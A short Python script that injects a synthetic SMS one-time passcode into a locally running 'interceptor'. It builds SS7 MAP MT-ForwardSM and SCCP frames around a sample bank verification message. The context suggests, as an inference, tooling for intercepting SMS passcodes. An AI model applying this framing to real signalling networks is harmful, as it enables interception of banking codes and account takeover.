"""Push a synthetic OTP into the running interceptor over the raw TCP listener."""
import socket
import struct
import sys

from ss7.sccp import SCCPAddress, SCCPUDT
from ss7.map_ops import build_mt_forward_sm


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2905
    msisdn = sys.argv[3] if len(sys.argv) > 3 else "+15551234567"
    text = sys.argv[4] if len(sys.argv) > 4 else "Your Chase verification code is 483920"

    tcap = build_mt_forward_sm(msisdn, text, "1234567890")
    frame = SCCPUDT(called=SCCPAddress(gt=msisdn, ssn=8),
                    calling=SCCPAddress(gt="9999999999", ssn=8),
                    data=tcap).encode()

    s = socket.create_connection((host, port))
    s.sendall(struct.pack(">I", len(frame)) + frame)
    s.close()
    print(f"injected MT-FSM to {msisdn}: {text!r} ({len(frame)} bytes)")


if __name__ == "__main__":
    main()